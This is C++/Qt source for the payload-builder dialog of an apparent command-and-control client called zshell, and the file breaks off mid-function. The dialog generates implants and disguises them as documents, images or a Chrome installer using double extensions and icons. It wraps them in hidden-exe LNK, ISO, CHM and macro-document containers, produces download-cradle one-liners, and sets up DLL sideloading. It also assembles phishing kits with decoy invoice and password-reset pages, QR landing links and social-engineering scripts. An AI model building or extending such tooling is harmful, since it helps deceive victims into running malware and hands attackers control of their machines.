#include "ui/dialogs/payload_dialog.h"

#include "core/app_state.h"
#include "net/transport_iface.h"
#include "ui/theme/theme_tokens.h"

#include <QApplication>
#include <QCheckBox>
#include <QClipboard>
#include <QComboBox>
#include <QDialogButtonBox>
#include <QFile>
#include <QFileDialog>
#include <QFileInfo>
#include <QFormLayout>
#include <QFrame>
#include <QHBoxLayout>
#include <QHeaderView>
#include <QJsonArray>
#include <QJsonDocument>
#include <QJsonObject>
#include <QJsonParseError>
#include <QLabel>
#include <QLineEdit>
#include <QListWidget>
#include <QPainter>
#include <QPixmap>
#include <QPlainTextEdit>
#include <QPointer>
#include <QPushButton>
#include <QScrollArea>
#include <QSplitter>
#include <QSvgRenderer>
#include <QTabWidget>
#include <QTableWidget>
#include <QTimer>
#include <QToolButton>
#include <QUrl>
#include <QUrlQuery>
#include <QVBoxLayout>

namespace zshell::ui {
namespace {

QJsonObject unwrapJson(const QByteArray& body, bool* ok = nullptr) {
    QJsonParseError pe{};
    const QJsonDocument doc = QJsonDocument::fromJson(body, &pe);
    if (pe.error != QJsonParseError::NoError || !doc.isObject()) {
        if (ok) *ok = false;
        return {};
    }
    if (ok) *ok = true;
    const QJsonObject root = doc.object();
    const QJsonValue data = root.value(QStringLiteral("data"));
    return data.isObject() ? data.toObject() : root;
}

QString extractJsonId(const QJsonObject& obj, const QString& key) {
    const QJsonValue v = obj.value(key);
    if (v.isString()) return v.toString();
    if (v.isDouble()) return QString::number(v.toInteger());
    return {};
}

QFormLayout* makeDialogForm(int labelWidth = 104) {
    auto* form = new QFormLayout();
    form->setContentsMargins(0, 0, 0, 0);
    form->setFieldGrowthPolicy(QFormLayout::ExpandingFieldsGrow);
    form->setLabelAlignment(Qt::AlignRight | Qt::AlignVCenter);
    form->setFormAlignment(Qt::AlignLeft | Qt::AlignTop);
    form->setHorizontalSpacing(12);
    form->setVerticalSpacing(8);
    form->setProperty("zshellLabelWidth", labelWidth);
    return form;
}

void addFormField(QFormLayout* form, QWidget* parent, const QString& labelText, QWidget* field) {
    auto* lbl = new QLabel(labelText, parent);
    lbl->setProperty("role", QStringLiteral("secondary"));
    lbl->setAlignment(Qt::AlignRight | Qt::AlignVCenter);
    const int w = form->property("zshellLabelWidth").toInt();
    if (w > 0) {
        lbl->setMinimumWidth(w);
    }
    form->addRow(lbl, field);
}

void addFormLayoutRow(QFormLayout* form, QWidget* parent, const QString& labelText, QLayout* rowLayout) {
    auto* lbl = new QLabel(labelText, parent);
    lbl->setProperty("role", QStringLiteral("secondary"));
    lbl->setAlignment(Qt::AlignRight | Qt::AlignVCenter);
    const int w = form->property("zshellLabelWidth").toInt();
    if (w > 0) {
        lbl->setMinimumWidth(w);
    }
    form->addRow(lbl, rowLayout);
}

QWidget* wrapInScrollArea(QWidget* page, const QString& scrollName) {
    auto* pageLayout = new QVBoxLayout(page);
    pageLayout->setContentsMargins(0, 0, 0, 0);
    pageLayout->setSpacing(0);

    auto* scroll = new QScrollArea(page);
    scroll->setObjectName(scrollName);
    scroll->setWidgetResizable(true);
    scroll->setFrameShape(QFrame::NoFrame);

    auto* body = new QWidget(scroll);
    body->setProperty("surface", QStringLiteral("canvas"));
    scroll->setWidget(body);
    pageLayout->addWidget(scroll);
    return body;
}

} // namespace

PayloadDialog::PayloadDialog(core::AppState* state,
                             net::TransportIface* api,
                             QWidget* parent)
    : QDialog(parent),
      m_state(state),
      m_api(api) {
    setWindowTitle(tr("生成载荷"));
    setModal(true);
    setMinimumSize(640, 520);
    resize(760, 660);

    m_pollTimer = new QTimer(this);
    m_pollTimer->setInterval(1200);
    connect(m_pollTimer, &QTimer::timeout, this, &PayloadDialog::pollBuildStatus);

    setupUi();
    populateListeners();
    if (m_api) {
        loadModules();
    }
}

void PayloadDialog::setupUi() {
    auto* root = new QVBoxLayout(this);
    root->setContentsMargins(18, 16, 18, 16);
    root->setSpacing(12);

    m_errorBanner = new QFrame(this);
    m_errorBanner->setObjectName(QStringLiteral("payloadErrorBanner"));
    m_errorBanner->setProperty("role", QStringLiteral("errorBanner"));
    auto* errLayout = new QHBoxLayout(m_errorBanner);
    errLayout->setContentsMargins(12, 8, 10, 8);
    errLayout->setSpacing(8);
    m_errorLabel = new QLabel(m_errorBanner);
    m_errorLabel->setProperty("role", QStringLiteral("error"));
    m_errorLabel->setWordWrap(true);
    errLayout->addWidget(m_errorLabel, 1);
    auto* errClose = new QToolButton(m_errorBanner);
    errClose->setText(tr("关闭"));
    errClose->setProperty("role", QStringLiteral("errorLink"));
    connect(errClose, &QToolButton::clicked, this, &PayloadDialog::clearErrorBanner);
    errLayout->addWidget(errClose);
    m_errorBanner->hide();
    root->addWidget(m_errorBanner);

    // Four tabs: the build form, fleet rollouts (GET /api/rollouts), the
    // delivery kit / landing QR tab, and the white-plus-black sideload tab
    // (POST /api/payloads/sideload). The build form carries build_version and
    // the optional agent-module selection.
    m_tabs = new QTabWidget(this);
    m_tabs->setObjectName(QStringLiteral("payloadTabs"));
    m_tabs->setDocumentMode(true);
    auto* generationPage = new QWidget(m_tabs);
    generationPage->setObjectName(QStringLiteral("payloadGenerationPage"));
    setupGenerationTab(generationPage);
    m_tabs->addTab(generationPage, tr("构建载荷"));
    auto* rolloutsPage = new QWidget(m_tabs);
    rolloutsPage->setObjectName(QStringLiteral("payloadRolloutsPage"));
    setupRolloutsTab(rolloutsPage);
    m_tabs->addTab(rolloutsPage, tr("Rollouts"));
    auto* kitPage = new QWidget(m_tabs);
    kitPage->setObjectName(QStringLiteral("payloadDeliveryKitPage"));
    setupDeliveryKitTab(kitPage);
    m_tabs->addTab(kitPage, tr("投递素材包"));
    auto* sideloadPage = new QWidget(m_tabs);
    sideloadPage->setObjectName(QStringLiteral("payloadSideloadPage"));
    setupSideloadTab(sideloadPage);
    m_tabs->addTab(sideloadPage, tr("白加黑"));
    root->addWidget(m_tabs, 1);

    auto* buttons = new QDialogButtonBox(QDialogButtonBox::Close, this);
    buttons->button(QDialogButtonBox::Close)->setText(tr("关闭"));
    connect(buttons, &QDialogButtonBox::rejected, this, &QDialog::reject);
    root->addWidget(buttons);
}

void PayloadDialog::setupGenerationTab(QWidget* page) {
    QWidget* body = wrapInScrollArea(page, QStringLiteral("payloadGenerationScroll"));
    auto* root = new QVBoxLayout(body);
    root->setContentsMargins(14, 12, 14, 12);
    root->setSpacing(10);

    auto* form = makeDialogForm(108);

    m_osCombo = new QComboBox(body);
    m_osCombo->setObjectName(QStringLiteral("payloadOsCombo"));
    m_osCombo->setFixedHeight(30);
    m_osCombo->addItems({QStringLiteral("windows"), QStringLiteral("linux")});
    addFormField(form, body, tr("目标系统"), m_osCombo);

    m_archCombo = new QComboBox(body);
    m_archCombo->setObjectName(QStringLiteral("payloadArchCombo"));
    m_archCombo->setFixedHeight(30);
    m_archCombo->addItems({QStringLiteral("amd64"), QStringLiteral("386"), QStringLiteral("arm64")});
    addFormField(form, body, tr("架构"), m_archCombo);

    m_formatCombo = new QComboBox(body);
    m_formatCombo->setObjectName(QStringLiteral("payloadFormatCombo"));
    m_formatCombo->setFixedHeight(30);
    m_formatCombo->addItems({
        QStringLiteral("exe"),
        QStringLiteral("dll"),
        QStringLiteral("shellcode"),
        QStringLiteral("ps1"),
    });
    addFormField(form, body, tr("输出格式"), m_formatCombo);

    m_disguiseCombo = new QComboBox(body);
    m_disguiseCombo->setObjectName(QStringLiteral("payloadDisguiseCombo"));
    m_disguiseCombo->setFixedHeight(30);
    m_disguiseCombo->addItem(tr("无伪装"), QString());
    m_disguiseCombo->addItem(tr("ZIP 压缩包 (.zip.exe)"), QStringLiteral("zip"));
    m_disguiseCombo->addItem(tr("PDF 文档 (.pdf.exe)"), QStringLiteral("pdf"));
    m_disguiseCombo->addItem(tr("Word 文档 (.docx.exe)"), QStringLiteral("doc"));
    m_disguiseCombo->addItem(tr("Excel 表格 (.xlsx.exe)"), QStringLiteral("xls"));
    m_disguiseCombo->addItem(tr("JPG 图片 (.jpg.exe)"), QStringLiteral("jpg"));
    m_disguiseCombo->addItem(tr("PNG 图片 (.png.exe)"), QStringLiteral("png"));
    m_disguiseCombo->addItem(tr("TXT 文本 (.txt.exe)"), QStringLiteral("txt"));
    m_disguiseCombo->addItem(tr("文件夹图标"), QStringLiteral("folder"));
    m_disguiseCombo->addItem(tr("Chrome 安装包"), QStringLiteral("chrome"));
    m_disguiseCombo->setToolTip(tr("仅 Windows EXE 生效：改写为双扩展名并嵌入对应图标/版本信息（如 invoice.zip.exe）"));
    addFormField(form, body, tr("伪装类型"), m_disguiseCombo);

    m_lnkDisguiseCheck = new QCheckBox(tr("同时生成快捷方式并打包为 ZIP（.lnk + 隐藏 exe）"), body);
    m_lnkDisguiseCheck->setObjectName(QStringLiteral("payloadLnkDisguiseCheck"));
    m_lnkDisguiseCheck->setToolTip(tr("勾选后服务端把 EXE 与带伪装图标的 .lnk 一起打成 ZIP 交付"));
    addFormField(form, body, tr("快捷方式封装"), m_lnkDisguiseCheck);

    auto updateDisguiseControls = [this]() {
        const bool exeWindows = m_osCombo->currentText() == QLatin1String("windows") &&
                                m_formatCombo->currentText() == QLatin1String("exe");
        if (m_disguiseCombo) m_disguiseCombo->setEnabled(exeWindows);
        if (m_lnkDisguiseCheck) m_lnkDisguiseCheck->setEnabled(exeWindows);
    };
    connect(m_osCombo, &QComboBox::currentTextChanged, this,
            [updateDisguiseControls](const QString&) { updateDisguiseControls(); });
    connect(m_formatCombo, &QComboBox::currentTextChanged, this,
            [updateDisguiseControls](const QString&) { updateDisguiseControls(); });
    updateDisguiseControls();

    m_listenerCombo = new QComboBox(body);
    m_listenerCombo->setObjectName(QStringLiteral("payloadListenerCombo"));
    m_listenerCombo->setFixedHeight(30);
    addFormField(form, body, tr("监听器"), m_listenerCombo);

    m_profileEdit = new QLineEdit(body);
    m_profileEdit->setObjectName(QStringLiteral("payloadProfileEdit"));
    m_profileEdit->setFixedHeight(30);
    m_profileEdit->setPlaceholderText(tr("留空使用监听器默认 Profile"));
    addFormField(form, body, tr("Profile"), m_profileEdit);

    m_filenameEdit = new QLineEdit(body);
    m_filenameEdit->setObjectName(QStringLiteral("payloadFilenameEdit"));
    m_filenameEdit->setFixedHeight(30);
    m_filenameEdit->setPlaceholderText(tr("可选输出文件名，如 beacon.exe"));
    addFormField(form, body, tr("文件名"), m_filenameEdit);

    m_buildVersionEdit = new QLineEdit(body);
    m_buildVersionEdit->setObjectName(QStringLiteral("payloadBuildVersionEdit"));
    m_buildVersionEdit->setFixedHeight(30);
    m_buildVersionEdit->setPlaceholderText(tr("可选构建版本标记，如 2026.12.18-a（字母数字 . _ + -）"));
    addFormField(form, body, tr("构建版本"), m_buildVersionEdit);

    m_moduleHostWatchDirEdit = new QLineEdit(body);
    m_moduleHostWatchDirEdit->setObjectName(QStringLiteral("payloadModuleHostWatchDirEdit"));
    m_moduleHostWatchDirEdit->setFixedHeight(30);
    m_moduleHostWatchDirEdit->setPlaceholderText(tr("可选：plugin_host 热加载目录，如 OtherPlugins（留空关闭）"));
    m_moduleHostWatchDirEdit->setToolTip(tr("仅 Windows 的 plugin_host 模块生效；相对路径相对于 Agent 可执行文件目录，每 5 秒扫描 .dll 并热加载/卸载"));
    addFormField(form, body, tr("插件热加载目录"), m_moduleHostWatchDirEdit);

    root->addLayout(form);

    // Optional module selection. Empty catalogue = server default (all modules).
    // Ticking no boxes explicitly asks for a core-only build ("core").
    auto* modulesCard = new QFrame(body);
    modulesCard->setProperty("panel", QStringLiteral("subtle"));
    auto* modulesRow = new QVBoxLayout(modulesCard);
    modulesRow->setContentsMargins(12, 10, 12, 10);
    modulesRow->setSpacing(6);
    auto* modulesHeader = new QHBoxLayout();
    auto* modulesLbl = new QLabel(tr("可选模块（勾选编入；全不选 = 仅核心）"), modulesCard);
    modulesLbl->setProperty("role", QStringLiteral("secondary"));
    modulesHeader->addWidget(modulesLbl);
    modulesHeader->addStretch(1);
    auto* refreshModulesBtn = new QPushButton(tr("刷新模块"), modulesCard);
    refreshModulesBtn->setObjectName(QStringLiteral("payloadRefreshModulesBtn"));
    refreshModulesBtn->setFixedHeight(26);
    connect(refreshModulesBtn, &QPushButton::clicked, this, &PayloadDialog::loadModules);
    modulesHeader->addWidget(refreshModulesBtn);
    modulesRow->addLayout(modulesHeader);

    m_moduleList = new QListWidget(modulesCard);
    m_moduleList->setObjectName(QStringLiteral("payloadModuleList"));
    m_moduleList->setFixedHeight(112);
    m_moduleList->setToolTip(tr("来自 GET /api/generate/modules 的 agent 模块目录"));
    modulesRow->addWidget(m_moduleList);
    root->addWidget(modulesCard);

    auto* actionRow = new QHBoxLayout();
    actionRow->setSpacing(8);

    m_generateBtn = new QPushButton(tr("构建载荷"), body);
    m_generateBtn->setObjectName(QStringLiteral("payloadGenerateBtn"));
    m_generateBtn->setProperty("variant", QStringLiteral("primary"));
    m_generateBtn->setFixedHeight(30);
    connect(m_generateBtn, &QPushButton::clicked, this, &PayloadDialog::generatePayload);
    actionRow->addWidget(m_generateBtn);

    m_cradleBtn = new QPushButton(tr("生成下载指令"), body);
    m_cradleBtn->setObjectName(QStringLiteral("payloadCradleBtn"));
    m_cradleBtn->setFixedHeight(30);
    connect(m_cradleBtn, &QPushButton::clicked, this, &PayloadDialog::generateOneLiner);
    actionRow->addWidget(m_cradleBtn);

    m_downloadBtn = new QPushButton(tr("保存载荷"), body);
    m_downloadBtn->setObjectName(QStringLiteral("payloadDownloadBtn"));
    m_downloadBtn->setFixedHeight(30);
    m_downloadBtn->setEnabled(false);
    connect(m_downloadBtn, &QPushButton::clicked, this, &PayloadDialog::downloadCurrentBuild);
    actionRow->addWidget(m_downloadBtn);

    actionRow->addStretch(1);
    root->addLayout(actionRow);

    m_buildStatusLabel = new QLabel(tr("状态：就绪"), body);
    m_buildStatusLabel->setProperty("role", QStringLiteral("secondary"));
    m_buildStatusLabel->setWordWrap(true);
    root->addWidget(m_buildStatusLabel);

    auto* cradleHeader = new QHBoxLayout();
    auto* cradleLbl = new QLabel(tr("下载指令 / Cradle"), body);
    cradleLbl->setProperty("role", QStringLiteral("secondary"));
    cradleHeader->addWidget(cradleLbl);
    cradleHeader->addStretch(1);
    m_copyCradleBtn = new QPushButton(tr("复制指令"), body);
    m_copyCradleBtn->setFixedHeight(26);
    connect(m_copyCradleBtn, &QPushButton::clicked, this, &PayloadDialog::copyCradle);
    cradleHeader->addWidget(m_copyCradleBtn);
    root->addLayout(cradleHeader);

    m_cradleEdit = new QPlainTextEdit(body);
    m_cradleEdit->setObjectName(QStringLiteral("payloadCradleEdit"));
    m_cradleEdit->setReadOnly(true);
    m_cradleEdit->setFont(theme::Tokens::monoFont(9.0));
    m_cradleEdit->setFixedHeight(96);
    m_cradleEdit->setPlaceholderText(tr("点击“生成下载指令”可生成一行式上线命令..."));
    root->addWidget(m_cradleEdit);
    root->addStretch(1);
}

void PayloadDialog::setupRolloutsTab(QWidget* page) {
    auto* root = new QVBoxLayout(page);
    root->setContentsMargins(14, 12, 14, 12);
    root->setSpacing(10);

    auto* header = new QHBoxLayout();
    auto* title = new QLabel(tr("发布与 Rollouts"), page);
    title->setProperty("role", QStringLiteral("sectionTitle"));
    header->addWidget(title);
    header->addStretch(1);
    m_refreshRolloutsBtn = new QPushButton(tr("刷新 Rollouts"), page);
    m_refreshRolloutsBtn->setObjectName(QStringLiteral("payloadRefreshRolloutsBtn"));
    m_refreshRolloutsBtn->setFixedHeight(28);
    connect(m_refreshRolloutsBtn, &QPushButton::clicked, this, &PayloadDialog::refreshRollouts);
    header->addWidget(m_refreshRolloutsBtn);
    root->addLayout(header);

    auto* splitter = new QSplitter(Qt::Vertical, page);
    splitter->setObjectName(QStringLiteral("payloadRolloutSplitter"));
    splitter->setChildrenCollapsible(false);

    auto* topPane = new QWidget(splitter);
    auto* topLayout = new QVBoxLayout(topPane);
    topLayout->setContentsMargins(0, 0, 0, 0);
    topLayout->setSpacing(8);

    m_rolloutTable = new QTableWidget(topPane);
    m_rolloutTable->setObjectName(QStringLiteral("payloadRolloutsTable"));
    m_rolloutTable->setColumnCount(7);
    m_rolloutTable->setHorizontalHeaderLabels({
        tr("ID"), tr("名称"), tr("状态"), tr("当前波次"), tr("失败阈值 %"),
        tr("自动回滚"), tr("创建时间"),
    });
    m_rolloutTable->setEditTriggers(QAbstractItemView::NoEditTriggers);
    m_rolloutTable->setSelectionBehavior(QAbstractItemView::SelectRows);
    m_rolloutTable->setAlternatingRowColors(true);
    m_rolloutTable->verticalHeader()->setVisible(false);
    m_rolloutTable->horizontalHeader()->setMinimumSectionSize(52);
    m_rolloutTable->horizontalHeader()->setStretchLastSection(true);
    m_rolloutTable->setColumnWidth(0, 56);
    m_rolloutTable->setColumnWidth(1, 130);
    m_rolloutTable->setColumnWidth(2, 84);
    m_rolloutTable->setColumnWidth(3, 76);
    m_rolloutTable->setColumnWidth(4, 84);
    m_rolloutTable->setColumnWidth(5, 76);
    m_rolloutTable->setMinimumHeight(140);
    connect(m_rolloutTable, &QTableWidget::itemSelectionChanged, this, [this]() {
        const auto selected = m_rolloutTable->selectedItems();
        if (selected.isEmpty()) {
            m_rolloutSelectedId.clear();
            updateRolloutControls();
            return;
        }
        const int row = m_rolloutTable->currentRow() >= 0 ? m_rolloutTable->currentRow() : selected.first()->row();
        const QTableWidgetItem* idItem = m_rolloutTable->item(row, 0);
        const QTableWidgetItem* statusItem = m_rolloutTable->item(row, 2);
        m_rolloutSelectedId = idItem ? idItem->text() : QString();
        m_rolloutSelectedStatus = statusItem ? statusItem->text() : QString();
        updateRolloutControls();
    });
    topLayout->addWidget(m_rolloutTable, 1);

    // Lifecycle controls for the selected rollout: pause/resume/cancel/rollback
    // (POST /api/rollouts/:id/<verb>) plus the per-wave assignment detail
    // (GET /api/rollouts/:id). The server owns the state machine; the client
    // only enables the verbs that are legal for the row's current status and
    // surfaces server refusals (409) verbatim.
    auto* actions = new QHBoxLayout();
    actions->setSpacing(8);
    auto makeAction = [topPane, actions](const QString& text, const QString& objectName, const QString& tip) {
        auto* btn = new QPushButton(text, topPane);
        btn->setObjectName(objectName);
        btn->setToolTip(tip);
        btn->setEnabled(false);
        btn->setFixedHeight(28);
        actions->addWidget(btn);
        return btn;
    };
    m_rolloutDetailBtn = makeAction(tr("查看分配"), QStringLiteral("payloadRolloutDetailBtn"),
                                    tr("读取所选 Rollout 的逐波次 Beacon 分配（GET /api/rollouts/:id）"));
    m_rolloutPauseBtn = makeAction(tr("暂停"), QStringLiteral("payloadRolloutPauseBtn"),
                                   tr("仅 running 状态可暂停；已下发的任务不会被取消"));
    m_rolloutResumeBtn = makeAction(tr("继续"), QStringLiteral("payloadRolloutResumeBtn"),
                                    tr("仅 paused 状态可继续：续上当前观察窗口或派发下一波"));
    m_rolloutCancelBtn = makeAction(tr("取消"), QStringLiteral("payloadRolloutCancelBtn"),
                                    tr("running 或 paused 可取消；不再派发后续波次"));
    m_rolloutCancelBtn->setProperty("variant", QStringLiteral("danger"));
    m_rolloutRollbackBtn = makeAction(tr("回滚"), QStringLiteral("payloadRolloutRollbackBtn"),
                                      tr("向该 Rollout 触及的 Beacon 下发回滚版本（需配置 rollback_release_id）"));
    actions->addStretch(1);
    topLayout->addLayout(actions);
    connect(m_rolloutDetailBtn, &QPushButton::clicked, this, &PayloadDialog::loadRolloutDetail);
    connect(m_rolloutPauseBtn, &QPushButton::clicked, this, &PayloadDialog::pauseSelectedRollout);
    connect(m_rolloutResumeBtn, &QPushButton::clicked, this, &PayloadDialog::resumeSelectedRollout);
    connect(m_rolloutCancelBtn, &QPushButton::clicked, this, &PayloadDialog::cancelSelectedRollout);
    connect(m_rolloutRollbackBtn, &QPushButton::clicked, this, &PayloadDialog::rollbackSelectedRollout);
    splitter->addWidget(topPane);

    auto* bottomPane = new QWidget(splitter);
    auto* bottomLayout = new QVBoxLayout(bottomPane);
    bottomLayout->setContentsMargins(0, 6, 0, 0);
    bottomLayout->setSpacing(6);

    m_rolloutAssignmentsLabel = new QLabel(tr("尚未查看分配明细"), bottomPane);
    m_rolloutAssignmentsLabel->setObjectName(QStringLiteral("payloadRolloutAssignmentsLabel"));
    m_rolloutAssignmentsLabel->setProperty("role", QStringLiteral("secondary"));
    m_rolloutAssignmentsLabel->setWordWrap(true);
    bottomLayout->addWidget(m_rolloutAssignmentsLabel);

    m_rolloutAssignmentsTable = new QTableWidget(bottomPane);
    m_rolloutAssignmentsTable->setObjectName(QStringLiteral("payloadRolloutAssignmentsTable"));
    m_rolloutAssignmentsTable->setColumnCount(6);
    m_rolloutAssignmentsTable->setHorizontalHeaderLabels({
        tr("波次"), tr("Beacon"), tr("状态"), tr("来源版本"), tr("目标版本"), tr("详情"),
    });
    m_rolloutAssignmentsTable->setEditTriggers(QAbstractItemView::NoEditTriggers);
    m_rolloutAssignmentsTable->setSelectionBehavior(QAbstractItemView::SelectRows);
    m_rolloutAssignmentsTable->setAlternatingRowColors(true);
    m_rolloutAssignmentsTable->verticalHeader()->setVisible(false);
    m_rolloutAssignmentsTable->horizontalHeader()->setMinimumSectionSize(52);
    m_rolloutAssignmentsTable->horizontalHeader()->setStretchLastSection(true);
    m_rolloutAssignmentsTable->setColumnWidth(0, 56);
    m_rolloutAssignmentsTable->setColumnWidth(1, 130);
    m_rolloutAssignmentsTable->setColumnWidth(2, 84);
    m_rolloutAssignmentsTable->setColumnWidth(3, 96);
    m_rolloutAssignmentsTable->setColumnWidth(4, 96);
    m_rolloutAssignmentsTable->setMinimumHeight(110);
    bottomLayout->addWidget(m_rolloutAssignmentsTable, 1);
    splitter->addWidget(bottomPane);

    splitter->setStretchFactor(0, 3);
    splitter->setStretchFactor(1, 2);
    splitter->setSizes({240, 160});
    root->addWidget(splitter, 1);

    m_rolloutStatusLabel = new QLabel(tr("尚未加载 Rollouts"), page);
    m_rolloutStatusLabel->setObjectName(QStringLiteral("payloadRolloutStatus"));
    m_rolloutStatusLabel->setProperty("role", QStringLiteral("secondary"));
    root->addWidget(m_rolloutStatusLabel);
}

// setupDeliveryKitTab builds the third tab: a themed delivery kit (payload +
// decoy HTML + .url shortcut + talk script + manifest) via
// POST /api/payloads/delivery-kit, plus a QR preview for the landing URL via
// GET /api/payloads/qr?format=svg. Nothing is persisted server-side.
void PayloadDialog::setupDeliveryKitTab(QWidget* page) {
    QWidget* body = wrapInScrollArea(page, QStringLiteral("payloadDeliveryKitScroll"));
    auto* root = new QVBoxLayout(body);
    root->setContentsMargins(14, 12, 14, 12);
    root->setSpacing(10);

    auto* intro = new QLabel(tr("把载荷、主题化诱饵页、快捷方式、话术模板与落地页链接/二维码打包为一个 zip（服务端内存生成，不落盘）。"), body);
    intro->setProperty("role", QStringLiteral("secondary"));
    intro->setWordWrap(true);
    root->addWidget(intro);

    auto* form = makeDialogForm(96);

    m_kitThemeCombo = new QComboBox(body);
    m_kitThemeCombo->setObjectName(QStringLiteral("payloadKitThemeCombo"));
    m_kitThemeCombo->setFixedHeight(30);
    m_kitThemeCombo->addItems({
        QStringLiteral("invoice"), QStringLiteral("password-reset"), QStringLiteral("security-notice"),
        QStringLiteral("hr-notice"), QStringLiteral("it-maintenance"), QStringLiteral("shipping"),
    });
    addFormField(form, body, tr("诱饵主题"), m_kitThemeCombo);

    m_kitTitleEdit = new QLineEdit(body);
    m_kitTitleEdit->setObjectName(QStringLiteral("payloadKitTitleEdit"));
    m_kitTitleEdit->setFixedHeight(30);
    m_kitTitleEdit->setPlaceholderText(tr("通知标题（单行，≤128 字节）"));
    addFormField(form, body, tr("标题"), m_kitTitleEdit);

    m_kitPayloadNameEdit = new QLineEdit(body);
    m_kitPayloadNameEdit->setObjectName(QStringLiteral("payloadKitPayloadNameEdit"));
    m_kitPayloadNameEdit->setFixedHeight(30);
    m_kitPayloadNameEdit->setPlaceholderText(QStringLiteral("invoice-q3.pdf.exe"));
    addFormField(form, body, tr("载荷文件名"), m_kitPayloadNameEdit);

    m_kitLandingEdit = new QLineEdit(body);
    m_kitLandingEdit->setObjectName(QStringLiteral("payloadKitLandingEdit"));
    m_kitLandingEdit->setFixedHeight(30);
    m_kitLandingEdit->setPlaceholderText(tr("落地页 URL（http/https，≤271 字节；可留空）"));
    addFormField(form, body, tr("落地页"), m_kitLandingEdit);

    m_kitShortcutEdit = new QLineEdit(body);
    m_kitShortcutEdit->setObjectName(QStringLiteral("payloadKitShortcutEdit"));
    m_kitShortcutEdit->setFixedHeight(30);
    m_kitShortcutEdit->setPlaceholderText(QStringLiteral("Portal.url"));
    addFormField(form, body, tr("快捷方式名"), m_kitShortcutEdit);

    m_kitTalkEdit = new QPlainTextEdit(body);
    m_kitTalkEdit->setObjectName(QStringLiteral("payloadKitTalkEdit"));
    m_kitTalkEdit->setFixedHeight(72);
    m_kitTalkEdit->setPlaceholderText(tr("话术模板（可留空，服务端用中文默认模板）"));
    addFormField(form, body, tr("话术模板"), m_kitTalkEdit);
    root->addLayout(form);

    auto* payloadRow = new QHBoxLayout();
    payloadRow->setSpacing(8);
    m_kitPayloadFileBtn = new QPushButton(tr("选择载荷文件..."), body);
    m_kitPayloadFileBtn->setObjectName(QStringLiteral("payloadKitPayloadFileBtn"));
    m_kitPayloadFileBtn->setFixedHeight(28);
    connect(m_kitPayloadFileBtn, &QPushButton::clicked, this, &PayloadDialog::chooseDeliveryKitPayload);
    payloadRow->addWidget(m_kitPayloadFileBtn);
    m_kitUseBuildBtn = new QPushButton(tr("使用最近构建产物"), body);
    m_kitUseBuildBtn->setObjectName(QStringLiteral("payloadKitUseBuildBtn"));
    m_kitUseBuildBtn->setFixedHeight(28);
    m_kitUseBuildBtn->setToolTip(tr("从 GET /generate/builds/<id>/download 取最近一次已完成的构建产物，填入投递素材包与封装导出共用载荷"));
    connect(m_kitUseBuildBtn, &QPushButton::clicked, this, &PayloadDialog::useRecentBuildPayload);
    payloadRow->addWidget(m_kitUseBuildBtn);
    auto* payloadHint = new QLabel(tr("未手动选择时，“生成素材包”与“导出封装”会自动下载最近一次已完成的构建产物；也可点左侧按钮立即填入。"), body);
    payloadHint->setProperty("role", QStringLiteral("secondary"));
    payloadHint->setWordWrap(true);
    payloadRow->addWidget(payloadHint, 1);
    root->addLayout(payloadRow);

    auto* actionRow = new QHBoxLayout();
    actionRow->setSpacing(8);
    m_kitGenerateBtn = new QPushButton(tr("生成素材包"), body);
    m_kitGenerateBtn->setObjectName(QStringLiteral("payloadKitGenerateBtn"));
    m_kitGenerateBtn->setProperty("variant", QStringLiteral("primary"));
    m_kitGenerateBtn->setFixedHeight(30);
    connect(m_kitGenerateBtn, &QPushButton::clicked, this, &PayloadDialog::generateDeliveryKit);
    actionRow->addWidget(m_kitGenerateBtn);

    m_kitSaveBtn = new QPushButton(tr("保存素材包"), body);
    m_kitSaveBtn->setObjectName(QStringLiteral("payloadKitSaveBtn"));
    m_kitSaveBtn->setFixedHeight(30);
    m_kitSaveBtn->setEnabled(false);
    connect(m_kitSaveBtn, &QPushButton::clicked, this, &PayloadDialog::saveDeliveryKit);
    actionRow->addWidget(m_kitSaveBtn);

    m_kitQrBtn = new QPushButton(tr("刷新二维码"), body);
    m_kitQrBtn->setObjectName(QStringLiteral("payloadKitQrBtn"));
    m_kitQrBtn->setFixedHeight(30);
    connect(m_kitQrBtn, &QPushButton::clicked, this, &PayloadDialog::refreshLandingQR);
    actionRow->addWidget(m_kitQrBtn);

    actionRow->addStretch(1);
    root->addLayout(actionRow);

    // Wrapper export card: the same selected payload is wrapped by
    // POST /generate/delivery in CHM, CMD LNK, ISO 9660, or hidden-exe ISO+LNK form.
    auto* exportCard = new QFrame(body);
    exportCard->setProperty("panel", QStringLiteral("subtle"));
    auto* exportCardLayout = new QVBoxLayout(exportCard);
    exportCardLayout->setContentsMargins(12, 10, 12, 10);
    exportCardLayout->setSpacing(8);

    auto* exportTitle = new QLabel(tr("单格式封装导出"), exportCard);
    exportTitle->setProperty("role", QStringLiteral("sectionTitle"));
    exportCardLayout->addWidget(exportTitle);

    auto* exportRow = new QHBoxLayout();
    exportRow->setSpacing(8);
    m_kitFormatCombo = new QComboBox(exportCard);
    m_kitFormatCombo->setObjectName(QStringLiteral("payloadKitFormatCombo"));
    m_kitFormatCombo->setFixedHeight(30);
    m_kitFormatCombo->setMinimumWidth(92);
    m_kitFormatCombo->addItem(QStringLiteral("chm"));
    m_kitFormatCombo->addItem(QStringLiteral("lnk"));
    m_kitFormatCombo->addItem(QStringLiteral("iso"));
    m_kitFormatCombo->addItem(QStringLiteral("iso_lnk"));
    m_kitFormatCombo->addItem(QStringLiteral("zip"));
    m_kitFormatCombo->addItem(QStringLiteral("docm"));
    m_kitFormatCombo->addItem(QStringLiteral("xlsm"));
    m_kitFormatCombo->setToolTip(tr("封装格式：chm（帮助文档）、lnk（cmd.exe 快捷方式）、iso（单文件镜像）、iso_lnk（可见快捷方式 + 隐藏 exe 镜像）、zip（ZIP 图标快捷方式 + 隐藏 exe 的归档）、docm（Word 宏文档）、xlsm（Excel 宏文档）"));
    exportRow->addWidget(m_kitFormatCombo);

    m_kitLnkCommandEdit = new QLineEdit(exportCard);
    m_kitLnkCommandEdit->setObjectName(QStringLiteral("payloadKitLnkCommandEdit"));
    m_kitLnkCommandEdit->setFixedHeight(30);
    m_kitLnkCommandEdit->setPlaceholderText(tr("LNK 命令（仅 lnk 格式使用），如 cmd.exe /c calc.exe"));
    exportRow->addWidget(m_kitLnkCommandEdit, 1);

    m_kitExportBtn = new QPushButton(tr("导出封装"), exportCard);
    m_kitExportBtn->setObjectName(QStringLiteral("payloadKitExportBtn"));
    m_kitExportBtn->setFixedHeight(30);
    m_kitExportBtn->setToolTip(tr("用所选载荷调用 POST /generate/delivery（format=所选格式）"));
